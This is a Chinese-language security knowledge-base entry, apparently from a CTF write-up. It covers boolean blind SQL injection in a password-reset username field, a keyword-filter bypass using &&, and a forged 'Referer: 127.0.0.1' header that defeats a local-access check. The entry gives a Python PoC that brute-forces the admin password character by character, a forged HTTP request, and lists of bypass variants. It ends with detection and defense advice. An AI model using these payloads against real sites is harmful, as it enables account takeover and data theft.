---
id: web-generic-sqli-forget-password-username-blind-ampersand-referer
title: 密码找回用户名布尔盲注：and/select 被过滤时用 && 替代直读同表 password 字段，登录后伪造 Referer 本地来源拿后续数据
type: scenario
domain: web
path: web/generic/sqli
technique: forget-password-username-boolean-blind-ampersand-bypass
tags:
- sqli
- blind
- boolean
- waf-bypass
- password-reset
- referer
- header
- auth
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1250
  verified_at: '2026-12-14T13:07:00+08:00'
  notes: 已对照原文核对用户名布尔盲注、&& 绕过与 Referer 本地来源伪造；未收录 flag 值
url: /docs/web/generic/sqli/web-generic-sqli-forget-password-username-blind-ampersand-referer/
draft: false
kb_aliases:
- 密码找回 SQL 注入
- forget.php 用户名盲注
- '&& 替代 and 绕过'
- 直读同表 password 字段
- Referer 本地来源伪造
---

## 一句话结论

密码找回接口把 `username` 直接拼进查询，用户名不存在时返回固定文案“no this user”，构成布尔盲注；黑名单过滤 `or`、`and`、`select` 时可用 `&&` 替代 `and`，且因为注入点就在 `users` 表的查询条件里，可直接引用同表 `password` 字段而不需要子查询；拿到管理员口令登录后，页面提示“管理员须从本地访问”，伪造 `Referer: 127.0.0.1` 即可通过该检查拿到剩余数据。

## 原理

- **布尔 oracle**：找回密码查询形如 `SELECT * FROM users WHERE username='<input>'`；用户名不存在返回“no this user”，存在则走后续流程。注入 `admin' && <条件>#` 后，条件真假决定返回文案，形成盲注。
- **为什么用 `&&`**：过滤规则删除/拦截 `or`、`and`、`select` 等关键词；MySQL 中 `&&` 与 `AND` 等价，且不含被禁子串，可继续构造复合条件。
- **为什么不需要 select**：注入发生在查询自身的 WHERE 条件里，`password` 是当前表列，可直接写 `ascii(substr(password,1,1))=102`，避免使用被过滤的 `select` 子查询。
- **Referer 本地来源检查**：登录管理员后，页面根据“请求是否来自本地”决定是否输出后续数据；实现只读取 `Referer` 头判断 `127.0.0.1`，而 Referer 完全由客户端控制，补上该头即可绕过。
- **成立边界**：找回密码接口未参数化且回显存在/不存在差异；管理员口令可爆破（逐位）；本地访问判断基于可伪造的请求头而非网络层来源。

## 触发条件

- 密码找回接口（如 `forget.php`）的用户名参数直接拼接进 SQL，且响应能区分用户是否存在。
- 黑名单过滤 `and`/`select` 等，但 `&&`、`ascii`、`substr`、`#` 可用。
- 管理员账号存在于同一 users 表，password 字段与登录校验一致。
- 登录后的敏感页面仅通过 Referer/Host 等请求头判断本地访问。

## 利用步骤

1. 提交 `username=admin' && 1=1#` 与 `username=admin' && 1=2#`，确认两种响应不同，建立布尔 oracle。
2. 按 `admin' && ascii(substr(password,{i},1))={j}#` 逐位爆出管理员口令。
3. 用爆出的口令登录管理员后台。
4. 访问受限页面时添加请求头 `Referer: 127.0.0.1`，获取原本仅“本地访问”可见的数据。
5. 若 Referer 被校验为完整 URL，可尝试 `Referer: http://127.0.0.1/` 或与实际站点同源的形式。

## PoC

```python
data = {"username": "admin' && ascii(substr(password,%d,1))=%d#" % (i, j)}
r = requests.post("http://target/index.php?file=forget", data=data)
if "no this user" not in r.text:
    password += chr(j)
```

```http
GET /index.php?file=admin HTTP/1.1
Host: target
Referer: 127.0.0.1
Cookie: PHPSESSID=<admin session>
```

## 变体与关联

- `and` 被过滤时还可用 `&&`、`||`、`xor`、大小写、内联注释等；`select` 被过滤时优先直读同表列，其次用 `innodb_table_stats` 等替代字典。
- 本地访问判断还常见于 Host、X-Forwarded-For、X-Real-IP 等请求头，均可伪造；应结合网络层 ACL 判断。
- 密码找回类接口还常见 token 可预测、验证码回显、用户枚举等缺陷。

## 检测与防御

- 检测：审计找回密码/用户查询接口的字符串拼接；日志关注 username 中的单引号、`&&`、`ascii(`、`substr(`、`#`；关注登录后请求的异常 Referer。
- 防御：SQL 参数化；统一错误文案避免用户枚举；本地访问限制应在服务器/网络层实现，不能信任 Referer/Host/XFF；对找回密码接口做速率限制与验证码。
